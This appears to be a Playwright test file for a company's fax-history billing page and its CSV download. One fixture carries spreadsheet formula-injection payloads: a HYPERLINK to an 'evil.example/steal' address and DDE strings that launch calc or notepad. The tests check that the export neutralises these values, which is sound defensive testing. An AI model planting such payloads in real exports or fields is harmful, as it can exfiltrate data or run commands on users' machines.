import { readFileSync } from 'node:fs';
import { expect, test, type Page } from '@playwright/test';
import {
  FAX_LINE,
  FAX_LINE_2,
  FAX_NUMBER_ROW,
  ME_UUID,
  OTHER_UUID,
  mockApi,
  refusal,
  signedIn,
  type MockOptions,
  type Recorder,
} from './support/api-mock';

/*
 * A company's fax history - docs/FAX-ROUND-3.md, section C.
 *
 * Billing > Licences & resources > Fax > History: a row per fax, from
 * POST /api/fax/ledger, with a range of days (the current month to start
 * with), a line, a direction and a status to narrow it by, pages of 25, and a
 * file of the whole range built in the browser.
 *
 * What is mostly checked is what was ASKED - the request body is the agreement
 * with a server written at the same time - and three things about what is
 * shown: a figure is printed as the server sent it, a figure it did not send
 * is words and never 0, and the file cannot be made to run anything.
 */

const GRACE_LINE = '+16146359495';

const now = new Date();
const pad = (value: number) => String(value).padStart(2, '0');
const monthOf = (year: number, month: number) => {
  const first = new Date(Date.UTC(year, month, 1));
  const last = new Date(Date.UTC(year, month + 1, 0));
  return {
    from: first.toISOString().slice(0, 10),
    to: last.toISOString().slice(0, 10),
    stamp: (day: number, hour: number, minute = 0) =>
      `${first.toISOString().slice(0, 8)}${pad(day)}T${pad(hour)}:${pad(minute)}:00.000Z`,
  };
};
const THIS_MONTH = monthOf(now.getUTCFullYear(), now.getUTCMonth());
const LAST_MONTH = monthOf(now.getUTCFullYear(), now.getUTCMonth() - 1);

const fax = (id: string, created_at: string, extra: Record<string, unknown> = {}) => ({
  fax_id: id,
  created_at,
  finished_at: created_at.replace(':00.000Z', ':45.000Z'),
  did_number: FAX_LINE,
  user_uuid: ME_UUID,
  user_name: 'Ada Lovelace',
  direction: 'outbound',
  remote_number: '+14155551000',
  status: 'delivered',
  failure_reason: null,
  pages: 3,
  settled_pages: 3,
  allowance_pages: 3,
  charged_pages: 0,
  rate: 0.007,
  cost: 0,
  refunded: false,
  ...extra,
});

/* Five faxes this month and one last month, each a different case. */
const LEDGER = [
  /* Partly beyond the allowance: charged for two pages at a rate under a cent. */
  fax('fax-a', THIS_MONTH.stamp(1, 9), { pages: 5, settled_pages: 5, allowance_pages: 3, charged_pages: 2, rate: 0.007, cost: 0.014 }),
  /* Received on Grace's line: costs nothing, and the server sends no money for it. */
  fax('fax-b', THIS_MONTH.stamp(1, 10), {
    did_number: GRACE_LINE, user_uuid: OTHER_UUID, user_name: 'Grace Hopper', direction: 'inbound', status: 'received',
    remote_number: '+13105550199', pages: 2, settled_pages: null, allowance_pages: null, charged_pages: null, rate: null, cost: null, refunded: null,
  }),
  /* Failed, and given back. */
  fax('fax-c', THIS_MONTH.stamp(1, 11), { status: 'failed', failure_reason: 'receiver_call_dropped', pages: 4, settled_pages: 0, allowance_pages: 0, charged_pages: 0, cost: 0, refunded: true }),
  /* Still going: nothing is settled, and the server says so with nulls. */
  fax('fax-d', THIS_MONTH.stamp(1, 12), { did_number: FAX_LINE_2, status: 'sending', finished_at: null, settled_pages: null, cost: null }),
  /* Things in it that are not ours to choose, each of which a spreadsheet would run. */
  fax('fax-e', THIS_MONTH.stamp(1, 13), {
    user_name: '=HYPERLINK("http://evil.example/steal","Ada")',
    remote_number: '@SUM(1+1)*cmd|\' /C calc\'!A0',
    status: 'failed',
    failure_reason: '-2+3+cmd|\' /C notepad\'!A1',
    refunded: 0.021,
  }),
  fax('fax-old', LAST_MONTH.stamp(15, 9), { remote_number: '+14155552222' }),
];

const LINES = [
  { ...FAX_NUMBER_ROW, uuid: 'did-fax-1', did_number: GRACE_LINE },
  { ...FAX_NUMBER_ROW, uuid: 'did-fax-2', did_number: FAX_LINE, user_uuid: ME_UUID, owner_uuid: ME_UUID, User: { first_name: 'Ada', last_name: 'Lovelace', email: 'ada@example.invalid', extension: '1001' } },
  { ...FAX_NUMBER_ROW, uuid: 'did-fax-3', did_number: FAX_LINE_2, user_uuid: ME_UUID, owner_uuid: ME_UUID, User: { first_name: 'Ada', last_name: 'Lovelace', email: 'ada@example.invalid', extension: '1001' } },
];

const openHistory = async (page: Page, options: MockOptions = {}): Promise<Recorder> => {
  const api = await mockApi(page, {
    fax: {},
    numbers: LINES,
    faxLicence: { held: 3, included_pages: 1000, max_pages_per_fax: 100 },
    faxLedger: LEDGER,
    ...options,
  });
  await signedIn(page);
  await page.goto('/admin-settings/billing/resources');
  await page.getByRole('button', { name: 'Fax', exact: true }).click();
  await expect(page.getByTestId('fax-history')).toBeVisible();
  return api;
};

const rows = (page: Page) => page.getByTestId('fax-history-row');
const row = (page: Page, text: string) => rows(page).filter({ hasText: text });
const asks = (api: Recorder) => api.calls.filter((call) => call.url.endsWith('/api/fax/ledger'));
const lastAsk = (api: Recorder) => asks(api).at(-1)?.body;

const sidewaysOverflow = (page: Page) =>
  page.evaluate(() => Math.max(0, document.documentElement.scrollWidth - window.innerWidth));

test.describe('the history table', () => {
  test('opens on the current month, newest first, asked for with nothing narrowed', async ({ page }) => {
    const api = await openHistory(page);
    await expect(rows(page)).toHaveCount(5);
    expect(asks(api)[0].body).toEqual({ from: THIS_MONTH.from, to: THIS_MONTH.to, page: 1, limit: 25 });

    await expect(page.getByTestId('fax-history-from')).toHaveValue(THIS_MONTH.from);
    await expect(page.getByTestId('fax-history-to')).toHaveValue(THIS_MONTH.to);
    await expect(page.getByTestId('fax-history-count')).toHaveText('Faxes 1 to 5 of 5');
    await expect(page.getByTestId('fax-history-page')).toHaveText('Page 1 of 1');
    /* Newest first, as the server sent them. Last month's fax is not here. */
    await expect(rows(page).first()).toContainText('Failed');
    await expect(rows(page).last()).toContainText('+14155551000');
    await expect(page.getByTestId('fax-history')).not.toContainText('+14155552222');
    /* Somebody who may buy numbers is shown every line, and told so. */
    await expect(page.getByTestId('fax-history-scope')).toHaveText('Every fax line on this account.');
  });

  test('money and pages are printed as the server sent them', async ({ page }) => {
    await openHistory(page);
    const charged = row(page, '09:00');
    await expect(charged).toContainText('Ada Lovelace');
    await expect(charged).toContainText('Sent');
    await expect(charged.getByTestId('fax-history-pages')).toHaveText('5');
    /* Under a cent: not rounded to $0.01, and not to $0.00. */
    await expect(charged.getByTestId('fax-history-rate')).toHaveText('$0.007');
    await expect(charged.getByTestId('fax-history-cost')).toHaveText('$0.014');

    /* A cost of 0 the server SENT is a figure. */
    const failed = row(page, '11:00');
    await expect(failed.getByTestId('fax-history-cost')).toHaveText('$0.00');
    await expect(failed).toContainText('receiver_call_dropped');
    await expect(failed).toContainText('Yes');
  });

  test('a figure the server did not send is words, never 0', async ({ page }) => {
    await openHistory(page);
    const received = row(page, GRACE_LINE);
    await expect(received).toContainText('Grace Hopper');
    await expect(received).toContainText('Received');
    await expect(received).toContainText('From');
    await expect(received.getByTestId('fax-history-rate')).toHaveText('Not set');
    await expect(received.getByTestId('fax-history-cost')).toHaveText('Not set');
    await expect(received).toContainText('Not settled');
    await expect(received).not.toContainText('$');

    const going = row(page, FAX_LINE_2);
    await expect(going).toContainText('In progress');
    await expect(going).toContainText('Not finished');
    await expect(going.getByTestId('fax-history-cost')).toHaveText('Not set');
  });

  test('what a caller or a customer typed is shown as text', async ({ page }) => {
    await openHistory(page);
    const hostile = row(page, '13:00');
    await expect(hostile).toContainText('=HYPERLINK("http://evil.example/steal","Ada")');
    /* Nothing in it became a link or an element. */
    expect(await hostile.locator('a').count()).toBe(0);
  });
});

test.describe('narrowing it', () => {
  test('a line, a direction and a status each send the contract field, from page 1', async ({ page }) => {
    const api = await openHistory(page);
    await expect(rows(page)).toHaveCount(5);

    /* The choices of line are the lines the usage answer listed. */
    await expect(page.getByTestId('fax-history-line').locator('option')).toHaveText([
      'Every line',
      `${GRACE_LINE} · Grace Hopper`,
      `${FAX_LINE} · Ada Lovelace`,
      `${FAX_LINE_2} · Ada Lovelace`,
    ]);

    await page.getByTestId('fax-history-line').selectOption(GRACE_LINE);
    await expect(rows(page)).toHaveCount(1);
    expect(lastAsk(api)).toEqual({ from: THIS_MONTH.from, to: THIS_MONTH.to, line: GRACE_LINE, page: 1, limit: 25 });

    await page.getByTestId('fax-history-line').selectOption('');
    await page.getByTestId('fax-history-direction').selectOption('outbound');
    await expect(rows(page)).toHaveCount(4);
    expect(lastAsk(api)).toEqual({ from: THIS_MONTH.from, to: THIS_MONTH.to, direction: 'outbound', page: 1, limit: 25 });

    await page.getByTestId('fax-history-status').selectOption('failed');
    await expect(rows(page)).toHaveCount(2);
    expect(lastAsk(api)).toEqual({ from: THIS_MONTH.from, to: THIS_MONTH.to, direction: 'outbound', status: 'failed', page: 1, limit: 25 });

    await page.getByTestId('fax-history-direction').selectOption('all');
    await page.getByTestId('fax-history-status').selectOption('pending');
    await expect(rows(page)).toHaveCount(1);
    await expect(rows(page)).toContainText('In progress');
    expect(lastAsk(api)).toEqual({ from: THIS_MONTH.from, to: THIS_MONTH.to, status: 'pending', page: 1, limit: 25 });

    await page.getByTestId('fax-history-status').selectOption('received');
    await expect(rows(page)).toHaveCount(1);
    await page.getByTestId('fax-history-direction').selectOption('outbound');
    await expect(page.getByTestId('fax-history-empty')).toHaveText('No faxes in these days with these filters.');
  });

  test('another range of days is asked for by its days', async ({ page }) => {
    const api = await openHistory(page);
    await expect(rows(page)).toHaveCount(5);

    await page.getByTestId('fax-history-from').fill(LAST_MONTH.from);
    await page.getByTestId('fax-history-to').fill(LAST_MONTH.to);
    await expect(rows(page)).toHaveCount(1);
    await expect(rows(page)).toContainText('+14155552222');
    expect(lastAsk(api)).toEqual({ from: LAST_MONTH.from, to: LAST_MONTH.to, page: 1, limit: 25 });

    /* Both months together. */
    await page.getByTestId('fax-history-to').fill(THIS_MONTH.to);
    await expect(rows(page)).toHaveCount(6);
  });

  test('a first day after the last is said, and nothing is asked for', async ({ page }) => {
    const api = await openHistory(page);
    await expect(rows(page)).toHaveCount(5);
    const before = asks(api).length;

    await page.getByTestId('fax-history-to').fill(LAST_MONTH.from);
    await expect(page.getByTestId('fax-history-range-problem')).toHaveText('The first day is after the last day.');
    await expect(rows(page)).toHaveCount(0);
    await expect(page.getByTestId('fax-history-download')).toBeDisabled();
    expect(asks(api).length).toBe(before);
  });
});

/* Sixty-one faxes this month: three pages of 25. */
const MANY = Array.from({ length: 61 }, (_, i) =>
  fax(`fax-${String(i).padStart(3, '0')}`, THIS_MONTH.stamp(1, Math.floor(i / 60), i % 60), { remote_number: `+1415555${String(1000 + i)}` }),
);

test.describe('pages', () => {
  test('25 a page, with where this page is in the whole', async ({ page }) => {
    const api = await openHistory(page, { faxLedger: MANY });
    await expect(rows(page)).toHaveCount(25);
    await expect(page.getByTestId('fax-history-count')).toHaveText('Faxes 1 to 25 of 61');
    await expect(page.getByTestId('fax-history-page')).toHaveText('Page 1 of 3');
    await expect(page.getByRole('button', { name: 'Previous' })).toBeDisabled();
    /* Newest first: the last one made is at the top. */
    await expect(rows(page).first()).toContainText('+14155551060');

    await page.getByRole('button', { name: 'Next' }).click();
    await expect(page.getByTestId('fax-history-count')).toHaveText('Faxes 26 to 50 of 61');
    expect(lastAsk(api)).toEqual({ from: THIS_MONTH.from, to: THIS_MONTH.to, page: 2, limit: 25 });

    await page.getByRole('button', { name: 'Next' }).click();
    await expect(page.getByTestId('fax-history-count')).toHaveText('Faxes 51 to 61 of 61');
    await expect(rows(page)).toHaveCount(11);
    await expect(page.getByRole('button', { name: 'Next' })).toBeDisabled();

    /* A change of filter goes back to the first page. */
    await page.getByTestId('fax-history-direction').selectOption('outbound');
    await expect(page.getByTestId('fax-history-page')).toHaveText('Page 1 of 3');
    expect(lastAsk(api)).toMatchObject({ page: 1, direction: 'outbound' });
  });
});

const download = async (page: Page) => {
  const [file] = await Promise.all([
    page.waitForEvent('download'),
    page.getByTestId('fax-history-download').click(),
  ]);
  const path = await file.path();
  return { name: file.suggestedFilename(), bytes: readFileSync(path) };
};

/* A small reader for the file as a spreadsheet would split it: quoted cells,
   doubled quotes, commas and line breaks inside quotes. */
const parseCsv = (text: string): string[][] => {
  const table: string[][] = [];
  let cells: string[] = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const char = text[i];
    if (quoted) {
      if (char === '"' && text[i + 1] === '"') {
        cell += '"';
        i += 1;
      } else if (char === '"') quoted = false;
      else cell += char;
    } else if (char === '"') quoted = true;
    else if (char === ',') {
      cells.push(cell);
      cell = '';
    } else if (char === '\r' && text[i + 1] === '\n') {
      cells.push(cell);
      table.push(cells);
      cells = [];
      cell = '';
      i += 1;
    } else cell += char;
  }
  if (cell || cells.length) table.push([...cells, cell]);
  return table;
};

test.describe('Download CSV', () => {
  test('every page of the chosen range and filters, in one file', async ({ page }) => {
    const api = await openHistory(page, { faxLedger: [...MANY, ...Array.from({ length: 150 }, (_, i) => fax(`more-${i}`, THIS_MONTH.stamp(2, 5, i % 60)))] });
    await expect(page.getByTestId('fax-history-count')).toHaveText('Faxes 1 to 25 of 211');
    const before = asks(api).length;

    const file = await download(page);
    expect(file.name).toBe(`fax-history_${THIS_MONTH.from}_${THIS_MONTH.to}.csv`);
    await expect(page.getByTestId('fax-history-download-note')).toHaveText('211 faxes written to the file.');

    /* Asked 200 at a time until the whole range was in hand. */
    expect(asks(api).slice(before).map((call) => call.body)).toEqual([
      { from: THIS_MONTH.from, to: THIS_MONTH.to, page: 1, limit: 200 },
      { from: THIS_MONTH.from, to: THIS_MONTH.to, page: 2, limit: 200 },
    ]);

    /* A UTF-8 byte-order mark, so Excel reads it as UTF-8. */
    expect([...file.bytes.subarray(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    const table = parseCsv(file.bytes.toString('utf8').slice(1));
    expect(table[0]).toEqual([
      'fax_id', 'created_at', 'finished_at', 'did_number', 'user_name', 'user_uuid', 'direction', 'remote_number',
      'status', 'failure_reason', 'pages', 'settled_pages', 'allowance_pages', 'charged_pages', 'rate', 'cost', 'refunded',
    ]);
    expect(table).toHaveLength(212);
    expect(new Set(table.slice(1).map((cells) => cells[0])).size).toBe(211);
  });

  test('the file carries the filters, and nothing in it can be run by a spreadsheet', async ({ page }) => {
    const api = await openHistory(page);
    await page.getByTestId('fax-history-status').selectOption('failed');
    await expect(rows(page)).toHaveCount(2);
    const before = asks(api).length;

    const file = await download(page);
    expect(asks(api).slice(before).map((call) => call.body)).toEqual([
      { from: THIS_MONTH.from, to: THIS_MONTH.to, status: 'failed', page: 1, limit: 200 },
    ]);

    const table = parseCsv(file.bytes.toString('utf8').slice(1));
    expect(table).toHaveLength(3);
    const [head, hostile, failed] = table;
    const cell = (cells: string[], name: string) => cells[head.indexOf(name)];

    /* Each value a spreadsheet would run - one that began with =, +, - or @ -
       now begins with an apostrophe, and is otherwise exactly what the server
       sent. A phone number is left as it is: a + and digits cannot call
       anything, and the apostrophe would show in the sheet and break a
       re-import. */
    expect(cell(hostile, 'user_name')).toBe(`'=HYPERLINK("http://evil.example/steal","Ada")`);
    expect(cell(hostile, 'remote_number')).toBe(`'@SUM(1+1)*cmd|' /C calc'!A0`);
    expect(cell(hostile, 'failure_reason')).toBe(`'-2+3+cmd|' /C notepad'!A1`);
    expect(cell(hostile, 'did_number')).toBe(FAX_LINE);
    const harmless = (value: string) => /^[+-]\d+(\.\d+)?$/.test(value) || /^\+\d[\d ]*$/.test(value);
    for (const cells of table.slice(1)) {
      for (const value of cells) {
        if (!harmless(value)) expect(value, `a cell a spreadsheet would run: ${value}`).not.toMatch(/^[=+\-@\t\r]/);
      }
    }

    /* Figures are figures, as sent; a yes/no is a word; a refund sent as an amount is the amount. */
    expect(cell(failed, 'pages')).toBe('4');
    expect(cell(failed, 'cost')).toBe('0');
    expect(cell(failed, 'refunded')).toBe('yes');
    expect(cell(hostile, 'rate')).toBe('0.007');
    expect(cell(hostile, 'refunded')).toBe('0.021');
    /* No file name, no document address: the ledger has none and the file adds none. */
    expect(file.bytes.toString('utf8')).not.toMatch(/https?:\/\/(?!evil\.example)|\.pdf/i);
  });

  test('when a page of it cannot be read, no file is made', async ({ page }) => {
    await openHistory(page);
    await expect(rows(page)).toHaveCount(5);
    await page.route('**/api/fax/ledger', (route) => route.fulfill({ status: 500, contentType: 'application/json', body: '{"success":false}' }));
    let downloads = 0;
    page.on('download', () => { downloads += 1; });

    await page.getByTestId('fax-history-download').click();
    await expect(page.getByTestId('fax-history-download-note')).toHaveText('The history could not be read all the way through, so no file was made. Try again.');
    expect(downloads).toBe(0);
  });
});

test.describe('whose history it is', () => {
  test('somebody who may not buy numbers is sent their own lines, and the page says so', async ({ page }) => {
    /* The usage answer follows the same rule, so it lists only their lines too. */
    const own = (did_number: string) => ({ did_number, user_uuid: ME_UUID, user_name: 'Ada Lovelace', used: 0, remaining: 1000, faxes: 0, pages: 0, charged_pages: 0, cost: 0 });
    await openHistory(page, {
      numberActions: { buy: false },
      faxUsage: { period: THIS_MONTH.from.slice(0, 7), included_pages: 1000, lines: [own(FAX_LINE), own(FAX_LINE_2)] },
    });
    await expect(page.getByTestId('fax-history-scope')).toHaveText(
      'Your own fax lines only. Somebody who may buy numbers for the company sees every line.',
    );
    /* Grace's fax is not theirs to see, and is not there. */
    await expect(rows(page)).toHaveCount(4);
    await expect(page.getByTestId('fax-history')).not.toContainText('Grace Hopper');
  });

  test('when the history cannot be read nothing is listed, and it says so', async ({ page }) => {
    await openHistory(page, { refuse: { '/api/fax/ledger': refusal('Unavailable.', undefined, 500) } });
    await expect(page.getByTestId('fax-history-unreadable')).toContainText('could not be read just now, so nothing is listed');
    await expect(rows(page)).toHaveCount(0);
    /* The fax lines above it are still there: one failing does not take the other down. */
    await expect(page.getByTestId('fax-usage-line')).toHaveCount(3);
  });
});

test.describe('on a phone', () => {
  test.use({ viewport: { width: 360, height: 640 } });

  test('the table scrolls inside its own box; the page does not scroll sideways', async ({ page }) => {
    await openHistory(page);
    await expect(rows(page)).toHaveCount(5);
    expect(await sidewaysOverflow(page), 'the page scrolls sideways').toBe(0);

    const box = page.getByTestId('fax-history-scroll');
    const size = await box.evaluate((el) => {
      const r = el.getBoundingClientRect();
      return { left: r.left, right: r.right, scrollWidth: el.scrollWidth, clientWidth: el.clientWidth };
    });
    expect(size.left).toBeGreaterThanOrEqual(-1);
    expect(size.right).toBeLessThanOrEqual(360 + 1);
    /* The table is wider than its box, and the box is what scrolls. */
    expect(size.scrollWidth).toBeGreaterThan(size.clientWidth);
    await rows(page).first().scrollIntoViewIfNeeded();
    await expect(rows(page).first().locator('td').last()).not.toBeInViewport();
    await box.evaluate((el) => { el.scrollLeft = el.scrollWidth; });
    await expect(rows(page).first().locator('td').last()).toBeInViewport();
    expect(await sidewaysOverflow(page)).toBe(0);

    /* The filters wrap inside the window and every one can be reached. */
    for (const id of ['fax-history-from', 'fax-history-to', 'fax-history-line', 'fax-history-direction', 'fax-history-status', 'fax-history-download']) {
      const control = await page.getByTestId(id).boundingBox();
      expect(control && control.x >= 0 && control.x + control.width <= 360 + 1, `${id} is outside the window`).toBe(true);
    }
  });
});
